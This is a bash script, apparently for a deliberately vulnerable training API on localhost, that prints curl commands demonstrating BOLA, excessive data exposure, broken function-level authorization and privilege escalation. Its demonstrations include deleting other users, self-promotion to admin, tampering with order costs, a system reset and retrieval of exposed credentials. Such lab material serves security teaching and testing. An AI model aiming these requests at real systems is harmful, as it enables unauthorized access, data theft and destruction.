#!/bin/bash
# Testing Script for Vulnerable API
# This script contains curl commands to test all the key vulnerabilities

API_URL="http://localhost:8080"
USER1_CREDS="-u john.doe:password123"
USER2_CREDS="-u jane.smith:securepass456"
ADMIN_CREDS="-u admin:admin123"

echo "=== VULNERABLE API TEST SCRIPT ==="
echo "Make sure the API is running on $API_URL"
echo ""

# Test 1: Login and see password exposed
echo "1. TEST BROKEN AUTHENTICATION - Password exposed in login response"
echo "Command: curl -X POST $API_URL/api/users/login -H 'Content-Type: application/json' -d '{\"username\":\"john.doe\",\"password\":\"password123\"}'"
echo ""

# Test 2: BOLA - User 2 accessing User 3's data
echo "2. TEST BROKEN OBJECT LEVEL AUTHORIZATION (BOLA) - User accessing other user's data"
echo "Command: curl $USER1_CREDS $API_URL/api/users/3"
echo "Expected: User john.doe (ID=2) can access jane.smith's (ID=3) private data including password!"
echo ""

# Test 3: Excessive Data Exposure - Get all users
echo "3. TEST EXCESSIVE DATA EXPOSURE - All users with passwords visible"
echo "Command: curl $USER1_CREDS $API_URL/api/users"
echo "Expected: All users' passwords are exposed in the response"
echo ""

# Test 4: BOLA - Access any order
echo "4. TEST BOLA ON ORDERS - User accessing other user's order"
echo "Command: curl $USER1_CREDS $API_URL/api/orders/4"
echo "Expected: User 2 can see User 3's order including internal costs!"
echo ""

# Test 5: BOLA - View another user's orders
echo "5. TEST BOLA - Get all orders of another user"
echo "Command: curl $USER1_CREDS $API_URL/api/orders/user/3"
echo "Expected: john.doe can see all of jane.smith's orders"
echo ""

# Test 6: Excessive Data Exposure - Internal costs visible
echo "6. TEST EXCESSIVE DATA EXPOSURE - Internal costs and profit margins exposed"
echo "Command: curl $USER1_CREDS $API_URL/api/orders/1"
echo "Expected: Internal cost, profit margin, and business notes are visible"
echo ""

# Test 7: Broken Function Level Authorization - Admin endpoint accessible by regular user
echo "7. TEST BROKEN FUNCTION LEVEL AUTHORIZATION - Regular user accessing admin stats"
echo "Command: curl $USER1_CREDS $API_URL/api/admin/stats"
echo "Expected: Regular user john.doe can access admin-only stats endpoint!"
echo ""

# Test 8: Broken Function Level Authorization - View admin logs
echo "8. TEST BROKEN FUNCTION LEVEL AUTHORIZATION - Regular user accessing admin logs"
echo "Command: curl $USER1_CREDS $API_URL/api/admin/logs"
echo "Expected: Regular user can see system logs"
echo ""

# Test 9: Broken Function Level Authorization - View sensitive backup info
echo "9. TEST BROKEN FUNCTION LEVEL AUTHORIZATION - Access sensitive backup and credentials"
echo "Command: curl $USER1_CREDS $API_URL/api/admin/backup-info"
echo "Expected: Database password and API keys exposed!"
echo ""

# Test 10: Broken Function Level Authorization - Privilege escalation
echo "10. TEST BROKEN FUNCTION LEVEL AUTHORIZATION - User promoting themselves to admin"
echo "Command: curl -X POST $USER1_CREDS $API_URL/api/admin/users/2/promote-to-admin"
echo "Expected: Regular user can make themselves admin!"
echo ""

# Test 11: BOLA + Privilege Escalation - Update another user's role
echo "11. TEST BOLA + PRIVILEGE ESCALATION - Change another user's role"
echo "Command: curl -X PUT $USER1_CREDS $API_URL/api/users/3 -H 'Content-Type: application/json' -d '{\"role\":\"ADMIN\"}'"
echo "Expected: john.doe can promote jane.smith to admin!"
echo ""

# Test 12: BOLA + Privilege Escalation - Modify order internal costs
echo "12. TEST BOLA + PRIVILEGE ESCALATION - Modify order internal costs"
echo "Command: curl -X PUT $USER1_CREDS $API_URL/api/orders/4 -H 'Content-Type: application/json' -d '{\"internalCost\":10.00,\"profitMargin\":2490.00}'"
echo "Expected: Can modify another user's order costs (accounting fraud!)"
echo ""

# Test 13: BOLA - Delete another user
echo "13. TEST BOLA - Delete another user"
echo "Command: curl -X DELETE $USER1_CREDS $API_URL/api/users/3"
echo "Expected: User 2 can delete user 3!"
echo ""

# Test 14: BOLA - Delete another user's order
echo "14. TEST BOLA - Delete another user's order"
echo "Command: curl -X DELETE $USER1_CREDS $API_URL/api/orders/5"
echo "Expected: User 2 can delete user 3's orders!"
echo ""

# Test 15: Security Misconfiguration - Access H2 Console
echo "15. TEST SECURITY MISCONFIGURATION - H2 Console exposed"
echo "URL: $API_URL/h2-console"
echo "Expected: Debug console is accessible (should never be in production!)"
echo ""

# Test 16: Create Order for Another User
echo "16. TEST BOLA - Create order for another user"
echo "Command: curl -X POST $USER1_CREDS $API_URL/api/orders -H 'Content-Type: application/json' -d '{\"userId\":3,\"orderNumber\":\"ORD-999\",\"totalAmount\":5000.00,\"status\":\"PENDING\"}'"
echo "Expected: john.doe can create orders in jane.smith's account!"
echo ""

# Test 17: System Reset!
echo "17. TEST BROKEN FUNCTION LEVEL AUTHORIZATION - System reset by regular user"
echo "Command: curl -X POST $USER1_CREDS $API_URL/api/admin/reset-system"
echo "Expected: Regular user can reset entire system!"
echo ""

echo ""
echo "=== HOW TO RUN ACTUAL TESTS ==="
echo ""
echo "OPTION A - Run individual commands:"
echo "  curl -u john.doe:password123 http://localhost:8080/api/users/3"
echo ""
echo "OPTION B - Load this file and run specific tests"
echo ""
echo "OPTION C - Use Postman:"
echo "  1. Set up Basic Auth with john.doe:password123"
echo "  2. Add requests for each endpoint"
echo "  3. Test by changing IDs"
echo ""
